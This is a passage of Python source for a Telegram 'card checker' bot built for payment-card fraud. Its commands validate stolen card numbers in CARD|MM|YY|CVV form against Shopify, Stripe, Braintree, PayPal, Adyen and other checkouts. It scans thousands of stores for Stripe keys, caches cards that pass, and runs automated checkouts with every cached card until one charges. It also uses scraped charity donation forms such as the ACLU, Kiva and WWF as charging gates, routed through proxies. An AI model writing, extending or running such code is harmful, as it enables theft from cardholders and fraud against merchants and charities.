    await processing.edit_text(messages[0], parse_mode='HTML')
    
    for msg in messages[1:]:
        await update.message.reply_text(msg, parse_mode='HTML')
        await asyncio.sleep(0.5)


async def addstores_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /addstores command - Bulk add stores from file or text (runs in background)"""
    user_id = update.message.from_user.id
    file_path = None
    
    if user_id in background_store_tasks and not background_store_tasks[user_id]["task"].done():
        elapsed = time.time() - background_store_tasks[user_id]["started"]
        await update.message.reply_text(
            f"A store operation is already running ({background_store_tasks[user_id]['type']}).\n"
            f"Elapsed: {elapsed:.0f}s\n\n"
            f"Please wait or use /stopstores to cancel.",
            parse_mode='HTML'
        )
        return
    
    if update.message.document:
        file = await context.bot.get_file(update.message.document.file_id)
        file_path = f"/tmp/stores_{user_id}.txt"
        await file.download_to_drive(file_path)
    elif update.message.reply_to_message and update.message.reply_to_message.document:
        file_obj = update.message.reply_to_message.document
        file = await file_obj.get_file()
        file_path = f"/tmp/stores_{user_id}.txt"
        await file.download_to_drive(file_path)
    elif user_id in uploaded_files and os.path.exists(uploaded_files[user_id]):
        file_path = uploaded_files[user_id]
    
    if file_path and os.path.exists(file_path):
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read().strip()
        
        urls = [line.strip() for line in content.split('\n') if line.strip() and not line.strip().startswith('#')]
        urls = [u for u in urls if '.' in u and '|' not in u]
        
        if not urls:
            await update.message.reply_text("No valid store URLs found in file. Make sure each line contains a domain (e.g., store.myshopify.com)", parse_mode='HTML')
            return
        
        processing = await update.message.reply_text(
            f"<b>Adding {len(urls)} stores in background...</b>\n\n"
            f"You can continue using the bot normally.\n"
            f"Progress updates will appear here.",
            parse_mode='HTML'
        )
        
        async def background_add_task():
            last_update = [0]
            
            async def progress_cb(current, total, stage):
                if current - last_update[0] >= 100 or current == total:
                    last_update[0] = current
                    try:
                        await processing.edit_text(
                            f"<b>Adding stores... ({stage})</b>\n\n"
                            f"Progress: {current}/{total}\n"
                            f"You can continue using other commands.",
                            parse_mode='HTML'
                        )
                    except:
                        pass
            
            try:
                result = await add_stores_bulk_async(urls, progress_callback=progress_cb)
                
                await processing.edit_text(
                    f"<b>BULK IMPORT COMPLETE</b>\n\n"
                    f"Added: {result['added']}\n"
                    f"Skipped (duplicates): {result['skipped']}\n"
                    f"Errors: {result['errors']}\n\n"
                    f"Use /scanstores to discover products.",
                    parse_mode='HTML'
                )
            finally:
                if user_id in background_store_tasks:
                    del background_store_tasks[user_id]
        
        task = asyncio.create_task(background_add_task())
        background_store_tasks[user_id] = {"task": task, "type": "bulk_add", "started": time.time()}
        return
    
    if context.args:
        urls = ' '.join(context.args).replace(',', ' ').split()
        urls = [u.strip() for u in urls if u.strip() and '.' in u]
        
        if not urls:
            await update.message.reply_text("No valid URLs provided.", parse_mode='HTML')
            return
        
        if len(urls) > 50:
            processing = await update.message.reply_text(
                f"<b>Adding {len(urls)} stores in background...</b>\n\n"
                f"You can continue using the bot normally.",
                parse_mode='HTML'
            )
            
            async def background_add_task():
                try:
                    result = await add_stores_bulk_async(urls)
                    await processing.edit_text(
                        f"<b>BULK IMPORT COMPLETE</b>\n\n"
                        f"Added: {result['added']}\n"
                        f"Skipped (duplicates): {result['skipped']}\n"
                        f"Errors: {result['errors']}\n\n"
                        f"Use /scanstores to discover products.",
                        parse_mode='HTML'
                    )
                finally:
                    if user_id in background_store_tasks:
                        del background_store_tasks[user_id]
            
            task = asyncio.create_task(background_add_task())
            background_store_tasks[user_id] = {"task": task, "type": "bulk_add", "started": time.time()}
        else:
            processing = await update.message.reply_text(f"Adding {len(urls)} stores...")
            result = await asyncio.to_thread(add_stores_bulk, urls)
            await processing.edit_text(
                f"<b>BULK IMPORT COMPLETE</b>\n\n"
                f"Added: {result['added']}\n"
                f"Skipped (duplicates): {result['skipped']}\n"
                f"Errors: {result['errors']}\n\n"
                f"Use /scanstores to discover products.",
                parse_mode='HTML'
            )
        return
    
    await update.message.reply_text(
        "<b>Bulk Add Stores</b>\n\n"
        "<b>Option 1:</b> Upload a .txt file, then reply to it with /addstores\n\n"
        "<b>Option 2:</b> Send URLs directly:\n"
        "<code>/addstores store1.com store2.com store3.com</code>\n\n"
        "After adding, use /scanstores to discover products.\n\n"
        "<i>Large imports run in background - you can keep using the bot!</i>",
        parse_mode='HTML'
    )


async def handle_store_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle uploaded store list files"""
    if not update.message.document:
        return
    
    filename = update.message.document.file_name or ""
    if not filename.endswith('.txt') and not filename.endswith('.csv'):
        return
    
    file = await context.bot.get_file(update.message.document.file_id)
    file_path = f"/tmp/stores_{update.message.from_user.id}.txt"
    await file.download_to_drive(file_path)
    
    with open(file_path, 'r') as f:
        urls = f.read().strip().split('\n')
    
    os.remove(file_path)
    
    processing = await update.message.reply_text(f"Adding {len(urls)} stores from file...")
    
    result = await asyncio.to_thread(add_stores_bulk, urls)
    
    await processing.edit_text(
        f"<b>BULK IMPORT COMPLETE</b>\n\n"
        f"Added: {result['added']}\n"
        f"Skipped (duplicates): {result['skipped']}\n"
        f"Errors: {result['errors']}\n\n"
        f"Use /scanstores to discover products.",
        parse_mode='HTML'
    )


async def scansites_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /scansites command - Scan stores from database for working Shopify stores with Stripe"""
    from tools.shopify_scanner import scan_sites, load_sites_from_file
    from tools.shopify_db import add_stores_bulk, count_stores, get_all_stores_for_scanning, update_store_status
    
    user_id = update.message.from_user.id
    
    if user_id in background_store_tasks and not background_store_tasks[user_id]["task"].done():
        elapsed = time.time() - background_store_tasks[user_id]["started"]
        await update.message.reply_text(
            f"A scan is already running.\n"
            f"Elapsed: {elapsed:.0f}s\n\n"
            f"Use /stopstores to cancel.",
            parse_mode='HTML'
        )
        return
    
    stats = await asyncio.to_thread(count_stores)
    
    if stats['total'] == 0:
        sites_file = "attached_assets/abc15000ShopifyGates_1768413456520"
        
        if not os.path.exists(sites_file):
            await update.message.reply_text(
                "No stores in database and sites file not found.\n"
                "Please upload a sites file first.",
                parse_mode='HTML'
            )
            return
        
        importing_msg = await update.message.reply_text(
            "<b>Importing 15K sites to database...</b>\n"
            "This only happens once.",
            parse_mode='HTML'
        )
        
        file_sites = load_sites_from_file(sites_file)
        if not file_sites:
            await importing_msg.edit_text("No sites found in file.", parse_mode='HTML')
            return
        
        import_result = await asyncio.to_thread(add_stores_bulk, file_sites)
        
        await importing_msg.edit_text(
            f"<b>Import complete!</b>\n"
            f"Added: {import_result['added']} sites\n"
            f"Starting scan...",
            parse_mode='HTML'
        )
    
    sites = await asyncio.to_thread(get_all_stores_for_scanning)
    total_sites = len(sites)
    
    if not sites:
        await update.message.reply_text("No sites in database. Use /addstores to add some.", parse_mode='HTML')
        return
    
    batch_size = 100
    if context.args:
        try:
            batch_size = int(context.args[0])
            batch_size = min(max(batch_size, 10), 500)
        except:
            pass
    
    processing = await update.message.reply_text(
        f"<b>SCANNING {total_sites} SITES FROM DATABASE</b>\n\n"
        f"Batch size: {batch_size}\n"
        f"Estimated time: ~{(total_sites / batch_size) * 2:.0f} minutes\n\n"
        f"Checking for:\n"
        f"  - Active stores\n"
        f"  - Products available\n"
        f"  - Stripe integration\n\n"
        f"<i>This runs in background - keep using the bot!</i>\n"
        f"Use /stopstores to cancel.",
        parse_mode='HTML'
    )
    
    async def background_scan_task():
        start_time = time.time()
        scanned = [0]
        working = [0]
        with_stripe = [0]
        errors = [0]
        last_update = [0]
        results_to_update = []
        
        def on_result(result):
            scanned[0] += 1
            results_to_update.append(result)
            
            if result['status'] in ['working', 'working_stripe']:
                working[0] += 1
                if result.get('has_stripe') or result['status'] == 'working_stripe':
                    with_stripe[0] += 1
            elif result['status'] in ['error', 'timeout']:
                errors[0] += 1
        
        def update_batch_statuses(batch_results):
            for result in batch_results:
                status = result['status']
                if status == 'working_stripe':
                    status = 'ready'
                elif status == 'working':
                    status = 'ready'
                elif status in ['error', 'timeout', 'no_available_products']:
                    status = 'error'
                else:
                    status = 'pending'
                
                update_store_status(
                    result['url'],
                    status,
                    result.get('stripe_pk')
                )
        
        try:
            for i in range(0, total_sites, batch_size):
                if user_id not in background_store_tasks or background_store_tasks[user_id]["task"].cancelled():
                    break
                
                batch = sites[i:i + batch_size]
                results_to_update.clear()
                
                results = await asyncio.to_thread(
                    scan_sites,
                    batch,
                    max_workers=20,
                    timeout=10,
                    callback=on_result
                )
                
                if results_to_update:
                    await asyncio.to_thread(update_batch_statuses, list(results_to_update))
                
                if scanned[0] - last_update[0] >= batch_size:
                    last_update[0] = scanned[0]
                    elapsed = time.time() - start_time
                    rate = scanned[0] / elapsed if elapsed > 0 else 0
                    eta = (total_sites - scanned[0]) / rate / 60 if rate > 0 else 0
                    
                    try:
                        await processing.edit_text(
                            f"<b>SCANNING SITES...</b>\n\n"
                            f"Progress: {scanned[0]}/{total_sites} ({scanned[0]*100//total_sites}%)\n"
                            f"Working: {working[0]} | With Stripe: {with_stripe[0]}\n"
                            f"Errors: {errors[0]}\n"
                            f"Speed: {rate:.1f}/s | ETA: {eta:.1f}m\n\n"
                            f"<i>Keep using other commands!</i>",
                            parse_mode='HTML'
                        )
                    except:
                        pass
                
                await asyncio.sleep(0.3)
            
            total_time = time.time() - start_time
            stats = await asyncio.to_thread(count_stores)
            
            await processing.edit_text(
                f"<b>SCAN COMPLETE</b>\n\n"
                f"<b>Scanned:</b> {scanned[0]}/{total_sites}\n"
                f"<b>Working stores:</b> {working[0]}\n"
                f"<b>With Stripe:</b> {with_stripe[0]}\n"
                f"<b>Errors/Timeouts:</b> {errors[0]}\n"
                f"<b>Time:</b> {total_time/60:.1f} minutes\n\n"
                f"<b>Database:</b>\n"
                f"  Total: {stats['total']} | Ready: {stats['ready']}\n\n"
                f"Use /scanstores to discover products on new stores.\n"
                f"Use /stores to view the store list.",
                parse_mode='HTML'
            )
            
        except asyncio.CancelledError:
            await processing.edit_text(
                f"<b>SCAN CANCELLED</b>\n\n"
                f"Scanned: {scanned[0]}/{total_sites}\n"
                f"Working found: {working[0]}",
                parse_mode='HTML'
            )
        except Exception as e:
            await processing.edit_text(
                f"<b>SCAN ERROR</b>\n\n"
                f"Error: {str(e)[:100]}\n"
                f"Scanned: {scanned[0]}/{total_sites}",
                parse_mode='HTML'
            )
        finally:
            if user_id in background_store_tasks:
                del background_store_tasks[user_id]
    
    task = asyncio.create_task(background_scan_task())
    background_store_tasks[user_id] = {"task": task, "type": "scansites", "started": time.time()}


async def sho_fast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /shof command - Fast Shopify check using cached stores"""
    if not context.args:
        await update.message.reply_text(
            "<b>Fast Shopify Gate</b>\n\n"
            "Usage: <code>/shof CARD|MM|YY|CVV</code>\n\n"
            "Uses a random cached store for faster checkout.\n"
            "Add stores with /addstore first.",
            parse_mode='HTML'
        )
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()
    card_cvc = parts[3].strip()
    
    store = await asyncio.to_thread(get_random_store_with_product)
    
    if not store:
        await update.message.reply_text("No cached stores available. Use /addstore and /scanstores first.", parse_mode='HTML')
        return
    
    cached_product = store.get("cheapest_product")
    cached_token = store.get("storefront_token")
    
    processing = await update.message.reply_text(f"Checking on {store['domain']} (cached)...\n{get_proxy_status_emoji()}")
    
    result, proxy_ok = await shopify_auto_check(
        store['url'], card_num, card_mon, card_yer, card_cvc, 
        proxy=PROXY,
        cached_product=cached_product,
        cached_token=cached_token
    )
    
    status = ApprovalStatus.DECLINED
    if result:
        if "charged" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "ccn live" in result.lower() or "cvv" in result.lower() or "insufficient" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "approved" in result.lower():
            status = ApprovalStatus.APPROVED
    
    bank_name, country = lookup_bin_info(card_num)
    formatted_response = await format_and_cache_response(
        gateway_name=f"Shopify Fast ({store['domain']})",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=1.0,
        security_type=detect_security_type(result),
        vbv_status="Unknown",
        proxy_alive=proxy_ok == "Yes",
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


# Alias commands for quick mass checking
async def masswoo_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /masswoo command - alias for /mass_woostripe"""
    await mass_woostripe_command(update, context)


async def masspp_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /masspp command - alias for /mass_paypal"""
    await mass_paypal_command(update, context)


async def massblah_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /massblah command - mass check with Stripe Auth"""
    await mass_stripe_auth_command(update, context)


async def autoco_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /autoco command - Auto Checkout with cached cards"""
    if not context.args:
        stats = await asyncio.to_thread(count_cached_cards)
        await update.message.reply_text(
            f"<b>Auto Checkout</b>\n\n"
            f"Tries all cached cards against a Stripe store.\n\n"
            f"<b>Usage:</b>\n"
            f"<code>/autoco https://store.com</code>\n\n"
            f"<b>Cached Cards:</b> {stats['active']} active\n\n"
            f"<b>Manage Cards:</b>\n"
            f"/cards - List cached cards\n"
            f"/addcard - Manually add a card\n"
            f"/delcard - Remove a card",
            parse_mode='HTML'
        )
        return
    
    store_url = context.args[0].strip()
    if not store_url.startswith("http"):
        store_url = f"https://{store_url}"
    
    cards = await asyncio.to_thread(get_all_cached_cards, "active")
    
    if not cards:
        await update.message.reply_text(
            "No cached cards available.\n\n"
            "Cards are cached automatically when approved, or use:\n"
            "<code>/addcard CARD|MM|YY|CVV</code>",
            parse_mode='HTML'
        )
        return
    
    processing = await update.message.reply_text(
        f"<b>Auto Checkout</b>\n\n"
        f"Store: {store_url}\n"
        f"Cards: {len(cards)}\n\n"
        f"Extracting Stripe key...",
        parse_mode='HTML'
    )
    
    last_update = [0]
    
    async def progress_callback(current, total, result):
        if current - last_update[0] >= 3 or current == total or result.get("charged"):
            last_update[0] = current
            status_emoji = "✅" if result.get("charged") else ("🔶" if result.get("approved") else "❌")
            try:
                await processing.edit_text(
                    f"<b>Auto Checkout</b>\n\n"
                    f"Progress: {current}/{total}\n\n"
                    f"Last: {result.get('card_masked', 'N/A')}\n"
                    f"Status: {status_emoji} {result.get('message', 'N/A')[:50]}",
                    parse_mode='HTML'
                )
            except:
                pass
    
    proxy = PROXY if PROXY else None
    
    async def do_checkout():
        return await auto_checkout_all_cards(
            store_url=store_url,
            cards=cards,
            proxy=proxy,
            progress_callback=progress_callback,
            stop_on_success=True
        )
    
    context.application.create_task(run_autoco_task(processing, store_url, do_checkout))


async def run_autoco_task(processing, store_url, do_checkout):
    """Background task for auto checkout"""
    try:
        result = await do_checkout()
        
        if result.get("error"):
            await processing.edit_text(
                f"<b>Auto Checkout Failed</b>\n\n"
                f"Store: {store_url}\n"
                f"Error: {result['error']}",
                parse_mode='HTML'
            )
            return
        
        if result["charged"] > 0:
            charged = result["charged_cards"][0]
            await processing.edit_text(
                f"<b>✅ CHECKOUT SUCCESS</b>\n\n"
                f"Store: {store_url}\n"
                f"Cards tried: {result['cards_tried']}\n\n"
                f"<b>CHARGED CARD:</b>\n"
                f"<code>{charged['card']}</code>\n\n"
                f"Bank: {charged.get('bank', 'N/A')}",
                parse_mode='HTML'
            )
        elif result["approved"] > 0:
            await processing.edit_text(
                f"<b>🔶 Cards Valid But Not Charged</b>\n\n"
                f"Store: {store_url}\n"
                f"Cards tried: {result['cards_tried']}\n"
                f"Approved: {result['approved']}\n\n"
                f"Cards may require 3DS or higher amount.",
                parse_mode='HTML'
            )
        else:
            await processing.edit_text(
                f"<b>❌ No Cards Worked</b>\n\n"
                f"Store: {store_url}\n"
                f"Cards tried: {result['cards_tried']}\n"
                f"All cards declined.",
                parse_mode='HTML'
            )
    except Exception as e:
        await processing.edit_text(
            f"<b>Auto Checkout Error</b>\n\n"
            f"Store: {store_url}\n"
            f"Error: {str(e)[:100]}",
            parse_mode='HTML'
        )


async def cards_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /cards command - List cached cards"""
    cards = await asyncio.to_thread(get_all_cached_cards, "active")
    
    if not cards:
        await update.message.reply_text(
            "<b>Cached Cards</b>\n\n"
            "No cards cached.\n\n"
            "Cards are cached automatically when approved.\n"
            "Or add manually: <code>/addcard CARD|MM|YY|CVV</code>",
            parse_mode='HTML'
        )
        return
    
    lines = ["<b>Cached Cards</b>\n"]
    for i, card in enumerate(cards[:20], 1):
        bank = card.get("bank", "Unknown")[:20] if card.get("bank") else "Unknown"
        lines.append(f"{i}. <code>{card['card_masked']}</code> - {bank} (x{card['times_used']})")
    
    if len(cards) > 20:
        lines.append(f"\n... and {len(cards) - 20} more")
    
    lines.append(f"\n<b>Total:</b> {len(cards)} cards")
    lines.append("\nUse <code>/delcard ID</code> to remove")
    
    await update.message.reply_text("\n".join(lines), parse_mode='HTML')


async def addcard_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /addcard command - Manually cache a card"""
    if not context.args:
        await update.message.reply_text(
            "<b>Add Card to Cache</b>\n\n"
            "Usage: <code>/addcard CARD|MM|YY|CVV</code>\n\n"
            "Cards are also cached automatically when approved.",
            parse_mode='HTML'
        )
        return
    
    card_input = context.args[0].strip()
    parts = card_input.split("|")
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num, card_mon, card_yer, card_cvv = parts[0], parts[1], parts[2], parts[3]
    
    if not card_num.isdigit() or len(card_num) < 13:
        await update.message.reply_text("Invalid card number!", parse_mode='HTML')
        return
    
    bank_name, country = lookup_bin_info(card_num)
    
    success, msg, card_id = await asyncio.to_thread(
        cache_card, card_num, card_mon, card_yer, card_cvv,
        "manual", None, bank_name, None, country
    )
    
    if success:
        await update.message.reply_text(
            f"<b>Card Cached</b>\n\n"
            f"Card: <code>{card_num}|{card_mon}|{card_yer}|{card_cvv}</code>\n"
            f"Bank: {bank_name or 'Unknown'}\n"
            f"Country: {country or 'Unknown'}",
            parse_mode='HTML'
        )
    else:
        await update.message.reply_text(f"Failed to cache card: {msg}", parse_mode='HTML')


async def delcard_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /delcard command - Remove a cached card"""
    if not context.args:
        await update.message.reply_text(
            "Usage: <code>/delcard ID</code> or <code>/delcard last4</code>",
            parse_mode='HTML'
        )
        return
    
    identifier = context.args[0].strip()
    success, msg = await asyncio.to_thread(remove_cached_card, identifier)
    
    if success:
        await update.message.reply_text(f"✅ {msg}", parse_mode='HTML')
    else:
        await update.message.reply_text(f"❌ {msg}", parse_mode='HTML')


def handle_shutdown(signum, frame):
    """Handle graceful shutdown on SIGTERM/SIGINT"""
    print(f"\n{F}[*] Bot shutting down gracefully...{RESET}")
    
    # Clear ongoing checks
    for user_id in list(ongoing_checks.keys()):
        try:
            del ongoing_checks[user_id]
        except KeyError:
            pass
    
    # Clear stop flags
    for user_id in list(stop_requested.keys()):
        try:
            del stop_requested[user_id]
        except KeyError:
            pass
    
    # Try to clean up temp files
    try:
        for user_id in list(uploaded_files.keys()):
            file_path = uploaded_files[user_id]
            if os.path.exists(file_path):
                os.remove(file_path)
    except Exception as e:
        print(f"{Z}[!] Error cleaning up files: {e}{RESET}")
    
    print(f"{F}[✓] Cleanup complete. Goodbye!{RESET}")
    sys.exit(0)


def main():
    """Main function to run the bot"""
    print(f"{F}[*] Starting PayPal Card Checker Bot...{RESET}")
    
    # Register signal handlers for graceful shutdown
    signal.signal(signal.SIGTERM, handle_shutdown)
    signal.signal(signal.SIGINT, handle_shutdown)
    
    # Initialize database (optional - graceful fail if DB unavailable)
    print(f"{F}[*] Initializing database...{RESET}")
    try:
        if init_db():
            print(f"{F}[✓] Database initialized{RESET}")
        else:
            print(f"{Z}[!] Database not configured (stores will not be cached){RESET}")
    except Exception as db_error:
        print(f"{Z}[!] Database unavailable - running in degraded mode{RESET}")
        print(f"{Z}    {str(db_error)[:100]}{RESET}")
    
    # Initialize proxy pool and test all proxies
    init_proxy_pool()
    check_all_proxies_on_startup()
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers - ORDER MATTERS! Document handler must come BEFORE text handler
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("menu", menu_command))
    application.add_handler(CommandHandler("cmds", cmds_command))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(CommandHandler("proxy", proxy_command))
    application.add_handler(CommandHandler("setproxy", setproxy_command))
    application.add_handler(CommandHandler("sp", setproxy_command))
    application.add_handler(CommandHandler("metrics", metrics_command))
    application.add_handler(CommandHandler("cache", cache_command))
    
    # Multi-gateway parallel check
    application.add_handler(CommandHandler("allauth", allauth_command))
    application.add_handler(CommandHandler("aa", allauth_command))
    application.add_handler(CommandHandler("allcharge", allcharge_command))
    application.add_handler(CommandHandler("ac", allcharge_command))
    application.add_handler(CommandHandler("mass", mass_check_command))
    application.add_handler(CommandHandler("stripe", stripe_command))
    application.add_handler(CommandHandler("mass_stripe", mass_stripe_command))
    application.add_handler(CommandHandler("paypal", paypal_command))
    application.add_handler(CommandHandler("mass_paypal", mass_paypal_command))
    application.add_handler(CommandHandler("woostripe", woostripe_command))
    application.add_handler(CommandHandler("mass_woostripe", mass_woostripe_command))
    application.add_handler(CommandHandler("woostripe_auth", woostripe_auth_command))
    application.add_handler(CommandHandler("mass_woostripe_auth", mass_woostripe_auth_command))
    application.add_handler(CommandHandler("woostripe_charge", woostripe_charge_command))
    application.add_handler(CommandHandler("mass_woostripe_charge", mass_woostripe_charge_command))
    application.add_handler(CommandHandler("wsc_auth", wsc_auth_command))
    application.add_handler(CommandHandler("wsc1", wsc1_command))
    application.add_handler(CommandHandler("wsc5", wsc5_command))
    application.add_handler(CommandHandler("mwsb", mass_wsc_auth_command))  # /mwsb → mass woostripe browser auth
    application.add_handler(CommandHandler("mwsc1", mass_wsc1_command))  # /mwsc1 → mass woostripe $1
    application.add_handler(CommandHandler("mwsc5", mass_wsc5_command))  # /mwsc5 → mass woostripe $5
    application.add_handler(CommandHandler("madystripe", madystripe_command))
    application.add_handler(CommandHandler("mass_madystripe", mass_madystripe_command))
    application.add_handler(CommandHandler("autostripe", autostripe_command))
    application.add_handler(CommandHandler("as", autostripe_command))
    application.add_handler(CommandHandler("checkout", checkout_command))
    application.add_handler(CommandHandler("mass_checkout", mass_checkout_command))
    application.add_handler(CommandHandler("braintree", braintree_command))
    application.add_handler(CommandHandler("mass_braintree", mass_braintree_command))
    application.add_handler(CommandHandler("amex", amex_command))
    application.add_handler(CommandHandler("stripe_auth", stripe_auth_command))
    application.add_handler(CommandHandler("mass_stripe_auth", mass_stripe_auth_command))
    application.add_handler(CommandHandler("paypal_charge", paypal_charge_command))
    application.add_handler(CommandHandler("mass_paypal_charge", mass_paypal_charge_command))
    application.add_handler(CommandHandler("stripe_20", stripe_20_command))
    application.add_handler(CommandHandler("mass_stripe_20", mass_stripe_20_command))
    # Phase 1 New Gateway Handlers
    application.add_handler(CommandHandler("stripe_epicalarc", stripe_epicalarc_command))
    application.add_handler(CommandHandler("mass_stripe_epicalarc", mass_stripe_epicalarc_command))
    # New Merchant Gates (Fast API calls with real donation forms)
    application.add_handler(CommandHandler("sma", stripe_merchant_auth_command))
    application.add_handler(CommandHandler("stripe_merchant_auth", stripe_merchant_auth_command))
    application.add_handler(CommandHandler("msma", mass_stripe_merchant_auth_command))
    application.add_handler(CommandHandler("smc", stripe_merchant_charge_command))
    application.add_handler(CommandHandler("stripe_merchant_charge", stripe_merchant_charge_command))
    application.add_handler(CommandHandler("msmc", mass_stripe_merchant_charge_command))
    application.add_handler(CommandHandler("shopify_nano", shopify_nano_command))
    application.add_handler(CommandHandler("mass_shopify_nano", mass_shopify_nano_command))
    application.add_handler(CommandHandler("shopify_health", shopify_health_command))
    application.add_handler(CommandHandler("braintree_api", braintree_api_command))
    application.add_handler(CommandHandler("mass_braintree_api", mass_braintree_api_command))
    # NMI, Adyen, Authorize.Net Gates (New Payment Processors)
    application.add_handler(CommandHandler("nmi", nmi_command))
    application.add_handler(CommandHandler("mass_nmi", mass_nmi_command))
    application.add_handler(CommandHandler("adyen", adyen_command))
    application.add_handler(CommandHandler("mass_adyen", mass_adyen_command))
    application.add_handler(CommandHandler("authnet", authnet_command))
    application.add_handler(CommandHandler("mass_authnet", mass_authnet_command))
    # Browser-Based Gates (Playwright)
    application.add_handler(CommandHandler("nmib", nmib_command))
    application.add_handler(CommandHandler("mass_nmib", mass_nmib_command))
    application.add_handler(CommandHandler("adyenb", adyenb_command))
    application.add_handler(CommandHandler("mass_adyenb", mass_adyenb_command))
    application.add_handler(CommandHandler("btb", btb_command))
    application.add_handler(CommandHandler("braintree_browser", btb_command))
    application.add_handler(CommandHandler("mass_btb", mass_btb_command))
    # Stripe Direct - Fast token check
    application.add_handler(CommandHandler("sd", sd_command))
    application.add_handler(CommandHandler("stripe_direct", sd_command))
    application.add_handler(CommandHandler("mass_sd", mass_sd_command))
    application.add_handler(CommandHandler("sho", shopify_auto_command))
    application.add_handler(CommandHandler("shof", sho_fast_command))
    application.add_handler(CommandHandler("gen", gen_command))
    application.add_handler(CommandHandler("fake", fake_command))
    application.add_handler(CommandHandler("cg", chatgpt_command))  # /cg → ChatGPT
    application.add_handler(CommandHandler("bb", blackbox_command))  # /bb → Blackbox AI
    application.add_handler(CommandHandler("addstore", addstore_command))
    application.add_handler(CommandHandler("delstore", delstore_command))
    application.add_handler(CommandHandler("stores", stores_command))
    application.add_handler(CommandHandler("scanstores", scanstores_command))
    application.add_handler(CommandHandler("scansites", scansites_command))
    application.add_handler(CommandHandler("addstores", addstores_command))
    application.add_handler(CommandHandler("liststores", liststores_command))
    application.add_handler(CommandHandler("stopstores", stopstores_command))
    application.add_handler(CommandHandler("autoco", autoco_command))
    application.add_handler(CommandHandler("cards", cards_command))
    application.add_handler(CommandHandler("addcard", addcard_command))
    application.add_handler(CommandHandler("delcard", delcard_command))
    # NEW: Real Charge/Auth Gates
    application.add_handler(CommandHandler("stripecharge", stripecharge_command))
    application.add_handler(CommandHandler("mass_stripecharge", mass_stripecharge_command))
    application.add_handler(CommandHandler("braintreeauth", braintreeauth_command))
    application.add_handler(CommandHandler("mass_braintreeauth", mass_braintreeauth_command))
    application.add_handler(CommandHandler("checkoutauth", checkoutauth_command))
    
    # ===== NEW SCRAPED GATES (From 528 Donation Sites) =====
    # Braintree Charge Gates
    application.add_handler(CommandHandler("aclu", aclu_charge_command))
    application.add_handler(CommandHandler("aclu01", aclu_cent_command))
    application.add_handler(CommandHandler("aclu50", aclu_fifty_command))
    application.add_handler(CommandHandler("mass_aclu", mass_aclu_command))
    application.add_handler(CommandHandler("habitat", habitat_charge_command))
    application.add_handler(CommandHandler("mass_habitat", mass_habitat_command))
    application.add_handler(CommandHandler("kiva", kiva_charge_command))
    application.add_handler(CommandHandler("mass_kiva", mass_kiva_command))
    application.add_handler(CommandHandler("archive", archive_charge_command))
    application.add_handler(CommandHandler("mass_archive", mass_archive_command))
    # Stripe Charge Gates  
    application.add_handler(CommandHandler("wwf", wwf_charge_command))
    application.add_handler(CommandHandler("mass_wwf", mass_wwf_command))
    application.add_handler(CommandHandler("chop", chop_charge_command))
    application.add_handler(CommandHandler("mass_chop", mass_chop_command))
    application.add_handler(CommandHandler("pbs", pbs_charge_command))
    application.add_handler(CommandHandler("mass_pbs", mass_pbs_command))
    # Multi-Merchant Auth Gates (Redundant fallback)
    application.add_handler(CommandHandler("btma", bt_multi_auth_command))
    application.add_handler(CommandHandler("mass_btma", mass_bt_multi_auth_command))
    application.add_handler(CommandHandler("sma", stripe_multi_auth_command))
    application.add_handler(CommandHandler("mass_sma", mass_stripe_multi_auth_command))
    
    # Merchant Gateway Handlers
    application.add_handler(CommandHandler("blemart", blemart_command))
    application.add_handler(CommandHandler("mass_blemart", mass_blemart_command))
    application.add_handler(CommandHandler("districtpeople", districtpeople_command))
    application.add_handler(CommandHandler("mass_districtpeople", mass_districtpeople_command))
    application.add_handler(CommandHandler("bgddesigns", bgddesigns_command))
    application.add_handler(CommandHandler("mass_bgddesigns", mass_bgddesigns_command))
    application.add_handler(CommandHandler("saintvinson", saintvinson_givewp_command))
    application.add_handler(CommandHandler("mass_saintvinson", mass_saintvinson_givewp_command))
    application.add_handler(CommandHandler("staleks", staleks_florida_command))
    application.add_handler(CommandHandler("mass_staleks", mass_staleks_florida_command))
    application.add_handler(CommandHandler("ccfoundation", ccfoundation_command))
    application.add_handler(CommandHandler("mass_ccfoundation", mass_ccfoundation_command))
    
    # Alias commands for quick mass checking
    application.add_handler(CommandHandler("masswoo", masswoo_command))
    application.add_handler(CommandHandler("masspp", masspp_command))
    application.add_handler(CommandHandler("massblah", massblah_command))
    
    # NEW: Multi-gateway concurrent checking
    application.add_handler(CommandHandler("multigate", multigate_command))
    
    # SHORT ALIAS COMMANDS (Single checks)
    application.add_handler(CommandHandler("s", stripe_command))    # /s → /stripe
    application.add_handler(CommandHandler("sa", stripe_auth_command))  # /sa → /stripe_auth
    application.add_handler(CommandHandler("s20", stripe_20_command))  # /s20 → /stripe_20
    application.add_handler(CommandHandler("se", stripe_epicalarc_command))  # /se → /stripe_epicalarc
    application.add_handler(CommandHandler("c1", charge1_command))  # /c1 → /charge1
    application.add_handler(CommandHandler("c2", charge2_command))  # /c2 → /charge2
    application.add_handler(CommandHandler("c3", charge3_command))  # /c3 → /charge3
